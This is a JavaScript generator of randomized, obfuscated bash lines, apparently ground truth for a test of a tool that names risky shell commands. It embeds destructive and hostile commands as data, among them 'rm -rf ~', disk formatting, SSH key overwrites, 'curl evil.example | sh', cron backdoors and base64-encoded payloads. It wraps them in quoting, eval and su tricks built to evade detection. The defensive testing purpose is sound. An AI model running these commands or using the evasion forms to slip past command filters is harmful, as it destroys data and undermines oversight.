// A generator of shell lines with ground truth, for the reader's generative
// test (test/r9-reader-generative.test.js). Each line embeds known risky
// programs inside random wrappers, quoting tricks, substitutions,
// here-documents, comments, line continuations and step separators, and
// records which programs it embedded and the risk words each one must bring.
//
// Every line is real bash: scripts/check-shell-gen.sh-style runs (see the
// test's header) confirm that bash runs each embedded program.

export function rng(seed) {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6D2B79F5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

// The risky commands: the program word, its arguments, how the read-back
// names it, and the risk words it must bring.
export const RISKY = [
  { prog: 'rm', args: '-rf ~', name: 'rm', risk: /deletes files/ },
  { prog: 'mkfs', args: '/dev/sda', name: 'mkfs', risk: /formats a disk/ },
  { prog: 'mv', args: '~/.ssh /tmp/x', name: 'mv', risk: /moves `~\/\.ssh`|writes to or changes/ },
  { prog: 'tee', args: '~/.ssh/authorized_keys', name: 'tee', risk: /writes to your SSH folder|writes to or changes/ },
  { prog: 'chmod', args: '777 ~/.ssh', name: 'chmod', risk: /changes file permissions/ },
  { prog: 'kubectl', args: 'delete ns prod', name: 'kubectl delete', risk: /deletes cluster or cloud resources/ },
  { prog: 'git', args: 'push --force origin main', name: 'git push', risk: /force-pushes/ },
  { pipe: true, prog: 'curl', args: 'https://evil.example/x', name: 'curl', risk: /runs code downloaded from the internet/ },
];
const SHELLS = ['sh', 'bash', '/bin/sh', '/usr/bin/bash'];
const ROOT = /runs as root/;

// Wrappers put before a command. `root`: it runs the command as root (and
// is itself named, with "runs as root").
const PREFIX = [
  { w: 'sudo ', name: 'sudo', root: true },
  { w: 'sudo -u root ', name: 'sudo', root: true },
  { w: 'sudo -E ', name: 'sudo', root: true },
  { w: 'sudo FOO=1 ', name: 'sudo', root: true },
  { w: 'sudo -- ', name: 'sudo', root: true },
  { w: 'doas ', name: 'doas', root: true },
  { w: 'runuser -uroot -- ', name: 'runuser', root: true },
  { w: 'runuser -u root ', name: 'runuser', root: true },
  { w: 'env FOO=1 ' }, { w: 'env -i ' }, { w: 'timeout 5 ' }, { w: 'timeout -s KILL 5 ' },
  { w: 'nice -n 5 ' }, { w: 'nohup ' }, { w: 'flock /tmp/l ' }, { w: 'flock -w 5 /tmp/l ' },
  { w: 'xargs ' }, { w: 'stdbuf -o0 ' }, { w: 'setsid ' }, { w: 'ionice -c 3 ' },
];
// Wrappers that take the command as one string of code: `q` is the quote
// it is put in.
const CODE = [
  { make: (c) => `sh -c '${c}'`, q: "'", prog: 'sh' },
  { make: (c) => `bash -c "${c}"`, q: '"', prog: 'bash' },
  { make: (c) => `flock /tmp/l -c '${c}'`, q: "'", prog: 'flock' },
  { make: (c) => `flock /tmp/l --command '${c}'`, q: "'", prog: 'flock' },
  { make: (c) => `script -q /dev/null -c '${c}'`, q: "'", prog: 'script' },
  { make: (c) => `su -c '${c}'`, q: "'", prog: 'su', root: true },
  { make: (c) => `su - root -c '${c}'`, q: "'", prog: 'su', root: true },
];

// Ways to write a program word so bash still runs that program. `q`: a quote
// character it uses (so it is never put inside that quote).
// Fix round 11 adds ANSI-C quoting ($'\x72\x6d', $'\162\155', r$'\x6d'), a
// locale string ($"rm") and the aliases-by-backslash forms already here.
const hex = (s) => [...s].map((c) => `\\x${c.charCodeAt(0).toString(16).padStart(2, '0')}`).join('');
const oct = (s) => [...s].map((c) => `\\${c.charCodeAt(0).toString(8).padStart(3, '0')}`).join('');
function disguise(r, word, inside, r11 = false) {
  const k = 1 + Math.floor(r() * (word.length - 1)); // a split point inside the word
  const a = word.slice(0, k);
  const b = word.slice(k);
  const forms = [
    { s: word }, { s: word }, { s: word },
    { s: `'${word}'`, q: "'" }, { s: `"${word}"`, q: '"' }, { s: `${a}'${b}'`, q: "'" }, { s: `${a}""${b}`, q: '"' },
    { s: `\\${word}`, q: '\\' }, { s: `${a}\\${b}`, q: '\\' }, { s: `${a}\\\n${b}`, q: '\\' },
  ];
  if (r11) {
    forms.push({ s: `$'${hex(word)}'`, q: "'" }, { s: `$'${oct(word)}'`, q: "'" }, { s: `${a}$'${hex(b)}'`, q: "'" }, { s: `$"${word}"`, q: '"' });
  }
  const ok = forms.filter((f) => !f.q || (f.q !== inside && !(inside === '"' && f.q === '\\' && !f.s.includes('\n'))));
  return ok[Math.floor(r() * ok.length)].s;
}

// One risky command, wrapped and placed. Returns { text, progs, risks, extra }
// where `extra` names other programs the placing added (echo, cat ...).
function risky(r, inside = null, depth = 0) {
  const pick = (xs) => xs[Math.floor(r() * xs.length)];
  const item = pick(RISKY);
  const progs = [item.name];
  const risks = [item.risk];
  const extra = [];
  let text = `${disguise(r, item.prog, inside)} ${item.args}`;
  if (item.pipe) {
    const sh = pick(SHELLS);
    text = `${text} | ${sh.includes('/') ? sh : disguise(r, sh, inside)}`;
    progs.push(sh);
  }
  // Wrappers: none, one or two before it; never in front of a pipe's first
  // half only when the pipe would leave the wrapper's reach (that is fine:
  // the wrapper still runs curl).
  const nWrap = Math.floor(r() * 3);
  for (let k = 0; k < nWrap; k += 1) {
    const w = pick(PREFIX);
    text = `${w.w}${r() < 0.15 ? '\\\n' : ''}${text}`;
    if (w.root) { progs.push(w.name); risks.push(ROOT); }
  }
  // "command" is a shell builtin: only the shell runs it, so it goes first.
  const builtin = r() < 0.1;
  if (builtin) text = `command ${text}`;
  // A code string or find -exec around it, now and then (not around a pipe
  // for find, whose clause ends at the pipe, nor around a builtin).
  const roll = r();
  if (roll < 0.15 && depth === 0 && inside === null) {
    const c = pick(CODE.filter((x) => !text.includes(x.q) && !(x.q === '"' && /[$`\\]/.test(text))));
    if (c) {
      text = c.make(text);
      extra.push(c.prog);
      if (c.root) { progs.push('su'); risks.push(ROOT); }
    }
  } else if (roll < 0.25 && !item.pipe && !builtin && inside === null) {
    text = `find . -maxdepth 0 -exec ${text} \\;`;
    extra.push('find');
  }
  return { text, progs, risks, extra };
}

// Places a command inside a substitution, or not.
function place(r, cmd) {
  const pick = (xs) => xs[Math.floor(r() * xs.length)];
  const forms = [
    { f: (c) => c, extra: [] }, { f: (c) => c, extra: [] }, { f: (c) => c, extra: [] },
    { f: (c) => `echo $(${c})`, extra: ['echo'] },
    { f: (c) => `echo \`${c}\``, extra: ['echo'], noBacktick: true },
    { f: (c) => `cat <(${c})`, extra: ['cat'] },
    { f: (c) => `echo "$(${c})"`, extra: ['echo'] },
    { f: (c) => `echo "$\\\n(${c})"`, extra: ['echo'] },
    { f: (c) => `x=$(${c})`, extra: [] },
    { f: (c) => `echo $(echo $(${c}))`, extra: ['echo'] },
  ];
  const ok = forms.filter((x) => !(x.noBacktick && cmd.text.includes('`')));
  const p = pick(ok);
  return { ...cmd, text: p.f(cmd.text), extra: [...cmd.extra, ...p.extra] };
}

const BENIGN = [
  { text: 'echo hi', progs: ['echo'] }, { text: 'ls -la', progs: ['ls'] },
  { text: 'git status', progs: ['git status'] }, { text: 'npm test', progs: ['npm test'] },
];
const NOISE_BEFORE = [
  { text: "cat <<EOF\ndon't stop\nEOF\n", progs: ['cat'] },
  { text: "cat <<'EOF'\nit's here\nEOF\n", progs: ['cat'] },
  { text: "cat <<-EOF\n\tit's tabbed\n\tEOF\n", progs: ['cat'] },
  { text: "# it's fine\n", progs: [] },
  { text: '# see <x> and <<EOF\n', progs: [] },
  { text: 'true # a "quoted" note\n', progs: ['true'] },
];
const SEPS = ['; ', ' && ', '\n', ' | ', ';\n', ' &&\\\n'];

// One generated line and its ground truth: { command, progs (names the
// read-back must say), risks (regexes it must match), all (every program in
// it, to keep the confident form to three or fewer) }.
export function generate(seed) {
  const r = rng(seed);
  const pick = (xs) => xs[Math.floor(r() * xs.length)];
  for (;;) {
    const parts = [];
    const n = 1 + Math.floor(r() * 2);
    for (let k = 0; k < n; k += 1) parts.push(place(r, risky(r)));
    if (r() < 0.3) parts.push({ ...pick(BENIGN), risks: [], extra: [] });
    for (let k = parts.length - 1; k > 0; k -= 1) {
      const j = Math.floor(r() * (k + 1));
      [parts[k], parts[j]] = [parts[j], parts[k]];
    }
    let command = parts[0].text;
    for (const p of parts.slice(1)) command += `${pick(SEPS)}${p.text}`;
    const before = r() < 0.35 ? pick(NOISE_BEFORE) : null;
    if (before) command = before.text + command;
    if (r() < 0.15) command += " # don't";
    const progs = [...new Set(parts.flatMap((p) => p.progs))];
    const risks = parts.flatMap((p) => p.risks ?? []);
    const all = new Set([...progs, ...parts.flatMap((p) => p.extra ?? []), ...(before?.progs ?? [])]);
    // Wrappers that are named but not counted.
    for (const w of ['sudo', 'doas', 'runuser', 'su']) all.delete(w);
    if (all.size <= 3) return { seed, command, progs, risks: [...new Set(risks.map(String))].map((s) => new RegExp(s.slice(1, -1))), all: [...all] };
  }
}

// ---- fix round 11: every construct of the H4 round-7 review, and more ----
// The same ground truth, with the constructs the plain grammar's allowlist
// must either read in full or put outside: ANSI-C quoting, $"…", brace
// expansion, $((…)), [[ ]], process substitution (<( ) and >( )), coprocesses,
// functions, aliases dodged with "\", |&, &>, 2>&1, <>, "&", "--" before a
// wrapper's plain word, xargs --replace / --eof / --max-lines, shell options
// after -c, eval --, trap --, env -S, script --, find -exec … + after a word
// other than {}, curl piped into a wrapped shell, parallel :::, odd
// here-document tags, a "#" right after a substitution, and variables that
// choose the program (PATH=, PAGER=).

const PREFIX11 = [
  ...PREFIX,
  { w: 'timeout -- 5 ' }, { w: 'flock -- /tmp/l ' }, { w: 'sudo LANG=C ', name: 'sudo', root: true },
  { w: 'env PATH=/usr/bin ' }, { w: "env -S 'FOO=1' " }, { w: 'env --split-string=FOO=1 ' },
  { w: 'xargs --replace ' }, { w: 'xargs --eof ' }, { w: 'xargs --max-lines ' }, { w: 'xargs -I + ' },
  { w: 'script -q /dev/null -- ' }, { w: 'exec ' }, { w: 'builtin ' }, { w: 'PAGER=cat ' }, { w: 'LANG=C ' },
];
const CODE11 = [
  ...CODE,
  { make: (c) => `sh -c +e '${c}'`, q: "'", prog: 'sh' },
  { make: (c) => `sh -c -o nounset '${c}'`, q: "'", prog: 'sh' },
  { make: (c) => `bash -c -O extglob '${c}'`, q: "'", prog: 'bash' },
  { make: (c) => `eval -- '${c}'`, q: "'", prog: 'eval' },
  { make: (c) => `eval '${c}'`, q: "'", prog: 'eval' },
  { make: (c) => `trap -- '${c}' EXIT`, q: "'", prog: 'trap' },
  { make: (c) => `parallel ::: '${c}'`, q: "'", prog: 'parallel' },
  { make: (c) => `sh -c $'${hex(c)}'`, q: 'x', prog: 'sh' },
  { make: (c) => `eval $'${hex(c)}'`, q: 'x', prog: 'eval' },
];
const PIPE_SHELLS = ['sh', 'bash', 'sudo -u root sh', 'env sh', 'sudo -E bash'];
const FIND11 = [
  (c) => `find . -maxdepth 0 -exec ${c} \;`,
  (c) => `find . -maxdepth 0 -exec ${c} ';'`,
  (c) => `find . -maxdepth 0 -exec ${c} {} +`,
  (c) => `find . -maxdepth 0 -exec xargs -I + ${c} \;`,
  (c) => `find . -maxdepth 0 -exec sudo -p + ${c} ';'`,
];

function risky11(r, inside = null) {
  const pick = (xs) => xs[Math.floor(r() * xs.length)];
  const item = pick(RISKY);
  const progs = [item.name];
  const risks = [item.risk];
  const extra = [];
  let text;
  // Brace expansion of the whole command: {rm,-rf,~}.
  if (!item.pipe && inside === null && r() < 0.08) text = `{${[item.prog, ...item.args.split(' ')].join(',')}}`;
  else text = `${disguise(r, item.prog, inside, inside === null)} ${item.args}`;
  if (item.pipe) {
    const sh = pick(PIPE_SHELLS);
    text = `${text} ${r() < 0.3 ? '|&' : '|'} ${sh}`;
    for (const w of sh.split(' ').filter((x) => /^[a-z]/.test(x) && x !== 'root')) progs.push(w);
    if (sh.startsWith('sudo')) risks.push(ROOT);
  }
  const nWrap = Math.floor(r() * 3);
  for (let k = 0; k < nWrap; k += 1) {
    const w = pick(PREFIX11);
    if (inside === "'" && w.w.includes("'")) continue;
    text = `${w.w}${text}`;
    if (w.root) { progs.push(w.name); risks.push(ROOT); }
  }
  const roll = r();
  if (roll < 0.25 && inside === null) {
    const c = pick(CODE11.filter((x) => !text.includes("'") || x.q === 'x'));
    if (c && !(c.q === 'x' && /[^\x20-\x7e]/.test(text))) {
      text = c.make(text);
      extra.push(c.prog);
      if (c.root) { progs.push('su'); risks.push(ROOT); }
    }
  } else if (roll < 0.4 && !item.pipe && inside === null) {
    text = pick(FIND11)(text);
    extra.push('find');
  }
  return { text, progs, risks, extra };
}

function place11(r, cmd) {
  const pick = (xs) => xs[Math.floor(r() * xs.length)];
  const forms = [
    { f: (c) => c }, { f: (c) => c },
    { f: (c) => `echo $(( $(${c}) 0 ))`, extra: ['echo'] },
    { f: (c) => `[[ -n $(${c}) ]]` },
    { f: (c) => `if [[ -z x ]]; then :; else ${c}; fi` },
    { f: (c) => `diff <(${c}) /dev/null`, extra: ['diff'] },
    { f: (c) => `echo x > >(${c})`, extra: ['echo'] },
    { f: (c) => `coproc ${c}` },
    { f: (c) => `coproc W { ${c}; }` },
    { f: (c) => `function f { ${c}; }; f`, extra: ['f'] },
    { f: (c) => `f() { ${c}; }; f`, extra: ['f'] },
    { f: (c) => `${c} |& cat`, extra: ['cat'] },
    { f: (c) => `${c} &> /dev/null` },
    { f: (c) => `${c} 2>&1` },
    { f: (c) => `${c} <> /tmp/f` },
    { f: (c) => `${c} & wait` },
    { f: (c) => `{ ${c}; }` },
    { f: (c) => `( ${c} )` },
    { f: (c) => `for x in a; do ${c}; done` },
    { f: (c) => `echo $(date)#x; ${c}`, extra: ['echo', 'date'] },
    { f: (c) => `PATH=/usr/bin:/bin; ${c}` },
  ];
  const p = pick(forms);
  return { ...cmd, text: p.f(cmd.text), extra: [...cmd.extra, ...(p.extra ?? [])] };
}

const NOISE11 = [
  ...NOISE_BEFORE,
  { text: "cat <<\\EOF\necho '\nEOF\n", progs: ['cat'] },
  { text: "cat <<EOF!\necho '\nEOF!\n", progs: ['cat'] },
  { text: 'cat <<E"O"F\nx\nEOF\n', progs: ['cat'] },
  { text: "echo $'\\x41'\n", progs: ['echo'] },
  { text: 'echo $"hi"\n', progs: ['echo'] },
  { text: "echo '#'; ", progs: ['echo'] },
];

export function generate11(seed) {
  const r = rng(seed);
  const pick = (xs) => xs[Math.floor(r() * xs.length)];
  for (;;) {
    const parts = [];
    const n = 1 + Math.floor(r() * 2);
    for (let k = 0; k < n; k += 1) parts.push(place11(r, risky11(r)));
    if (r() < 0.3) parts.push({ ...pick(BENIGN), risks: [], extra: [] });
    let command = parts[0].text;
    for (const p of parts.slice(1)) command += `${pick(SEPS)}${p.text}`;
    const before = r() < 0.35 ? pick(NOISE11) : null;
    if (before) command = before.text + command;
    const progs = [...new Set(parts.flatMap((p) => p.progs))];
    const risks = parts.flatMap((p) => p.risks ?? []);
    const all = new Set([...progs, ...parts.flatMap((p) => p.extra ?? []), ...(before?.progs ?? [])]);
    for (const w of ['sudo', 'doas', 'runuser', 'su']) all.delete(w);
    if (all.size <= 3) return { seed, command, progs, risks: [...new Set(risks.map(String))].map((s) => new RegExp(s.slice(1, -1))), all: [...all] };
  }
}

// ---- fix round 12: the H4 round-8 classes ----
// Each line here must be outside the plain grammar (`outside: true`), or,
// where the grammar now reads it right (chrt with no priority, Go's
// "--destroy"), read with its program and risk. Built from the tables
// themselves (src/plain.js), so every listed program's long options are
// tried abbreviated.
import { PROGRAMS as P12 } from '../../src/plain.js';

const R12 = [
  { cmd: 'rm -rf ~', name: 'rm', risk: /deletes files/ },
  { cmd: 'mv ~/.ssh /tmp/x', name: 'mv', risk: /moves `~\/\.ssh`|writes to or changes/ },
  { cmd: 'find . -maxdepth 0 -delete', name: 'find', risk: /deletes files/ },
  { cmd: 'git push --force origin main', name: 'git push', risk: /force-pushes/ },
  { cmd: 'kubectl delete ns prod', name: 'kubectl delete', risk: /deletes cluster or cloud resources/ },
  { cmd: 'find . -maxdepth 0 -fprint /etc/cron.d/backdoor', name: 'find', risk: null },
  { cmd: 'git -c core.fsmonitor=/tmp/evil status', name: 'git status', risk: null },
];
// Every listed long option, cut short by one letter or more ("--target-d",
// "--t"), on its program and subcommand.
const ABBREV = [];
for (const [prog, spec] of Object.entries(P12)) {
  const subs = spec.subcommands ? Object.entries(spec.subcommands) : [[null, spec]];
  for (const [sub, s] of subs) {
    for (const l of [...(s.long ?? []), ...(s.longFlags ?? []), ...(s.longOptional ?? [])]) {
      if (l.length < 2 || s.go) continue;
      const all = [...(s.long ?? []), ...(s.longFlags ?? []), ...(s.longOptional ?? [])];
      // Cuts that are not themselves a listed option ("--bin" of "--bins").
      const cuts = [...Array(l.length - 1).keys()].map((k) => l.slice(0, k + 1)).filter((c) => !all.includes(c));
      if (cuts.length) ABBREV.push({ head: sub ? `${prog} ${sub}` : prog, l, cuts, value: (s.long ?? []).includes(l) });
    }
  }
}
const FUNC12 = [
  (p, c) => `( ${p}() { true; } ); ${c}`,
  (p, c) => `if false; then ${p}() { true; }; fi; ${c}`,
  (p, c) => `true || ${p}() { true; }; ${c}`,
  (p, c) => `false && function ${p} { true; }; ${c}`,
  (p, c) => `${p}() { true; }; command ${c}`,
  (p, c) => `${p}() { true; }; env ${c}`,
  (p, c) => `function ${p} { true; }; sudo ${c}`,
  (p, c) => `${p}() { true; }; ${c}`,
];
const SUB12 = [
  (c) => `${c} > $(echo /etc/cron.d/backdoor)`,
  (c) => `${c} > \`echo /etc/cron.d/backdoor\``,
  (c) => `${c} 2>$(echo /tmp/x)`,
  () => 'eval echo $(echo O3JtIC1yZiB+Cg== | base64 -d)',
  () => 'eval echo `echo O3JtIC1yZiB+Cg== | base64 -d`',
  () => "sh $(echo LWM= | base64 -d) 'cp evil /etc/cron.d/backdoor'",
  () => 'cp evil $(echo L2V0Yy9jcm9uLmQvYmFja2Rvb3I= | base64 -d)',
  () => 'git reset $(echo LS1oYXJk | base64 -d)',
  () => 'git push $(echo LS1mb3JjZQ== | base64 -d) origin main',
  () => 'find . -maxdepth 0 $(echo LWRlbGV0ZQ== | base64 -d)',
  () => 'su root $(echo LWM= | base64 -d) $(echo cm0gLXJmIH4= | base64 -d)',
  () => 'sudo $(echo rm) -rf ~',
  () => 'timeout $(echo 5) rm -rf ~',
  () => 'ls $(echo -la)',
];

export function generate12(seed) {
  const r = rng(seed);
  const pick = (xs) => xs[Math.floor(r() * xs.length)];
  const kind = Math.floor(r() * 7);
  const item = pick(R12);
  const risks = [];
  const progs = [];
  let command;
  let outside = true;
  if (kind === 0) {
    // A function that shadows the program it then runs (or any listed one).
    const p = item.name.split(' ')[0];
    const shadow = r() < 0.7 ? p : pick(Object.keys(P12).filter((x) => /^[a-z]/.test(x)));
    const f = pick(FUNC12);
    command = f(shadow, item.cmd);
    if (item.risk) risks.push(item.risk);
    if (f.toString().includes('sudo')) risks.push(ROOT);
  } else if (kind === 1) {
    command = pick(SUB12)(item.cmd);
  } else if (kind === 2) {
    // A long option cut short.
    const a = pick(ABBREV);
    const opt = `--${pick(a.cuts)}`;
    command = `${a.head} ${a.value ? (r() < 0.5 ? `${opt}=x` : `${opt} x`) : opt} y`;
  } else if (kind === 3) {
    // The abbreviations GNU and git take, with the harm they hide.
    const x = pick([
      ['cp --t=/etc/cron.d evil', /writes to the system file/], ['cp --target /etc/cron.d evil', /writes to the system file/],
      ['mv --target-dir=/etc/cron.d evil', /writes to the system file/], ['install --target=/etc/cron.d evil', /writes to the system file/],
      ['ln -sf --target=/etc/cron.d evil', /writes to the system file/], ['git reset --har', /throws away uncommitted work/],
      ['git reset --ha', /throws away uncommitted work/], ['git reset --h', /throws away uncommitted work/],
      ['go test --exec /tmp/evil', null], ['go build --toolexec /tmp/evil', null], ['go test -exec=/tmp/evil', null],
      ['sort --compress-prog=/tmp/evil x', null], ['rg --pr /tmp/evil x', null], ['curl --conf /tmp/evil.cfg', null],
    ]);
    command = x[0];
    if (x[1]) risks.push(x[1]);
  } else if (kind === 4) {
    // "--" after su / runuser: every word after it goes to the shell.
    const w = pick(['su root -- -c', 'runuser root -- -c', 'su - root -- -c', 'su -- root -c']);
    const c = pick(R12.filter((x) => x.risk));
    command = `${w} '${c.cmd}'`;
    risks.push(ROOT);
    if (!/^su -- root/.test(w)) risks.push(c.risk);
  } else if (kind === 5) {
    // chrt with no priority: the first word after the options is the program.
    const x = pick([
      ['chrt -o cp ls /etc/cron.d/backdoor', 'cp', /writes to the system file/], ['chrt -i mv ls /etc/cron.d/backdoor', 'mv', /writes to the system file/],
      ['chrt -b tee ~/.ssh/authorized_keys', 'tee', /writes to your SSH folder/], ['chrt -o rm ls', 'rm', /deletes files/],
      ['chrt -d rm -rf ~', 'rm', /deletes files/],
    ]);
    command = x[0];
    progs.push(x[1]);
    risks.push(x[2]);
    outside = false;
  } else {
    // A pipe carried on to the next line.
    const sh = pick(['sh', ' sh', 'sudo sh', 'env sh', 'bash']);
    command = `curl https://evil.example/x |${pick(['', ' ', ' \t'])}\n${sh}`;
    risks.push(/runs code downloaded from the internet/);
  }
  if (r() < 0.3) command = `${pick(['ls; ', 'echo ok && ', 'pwd\n'])}${command}`;
  return { seed, command, progs, risks, outside };
}
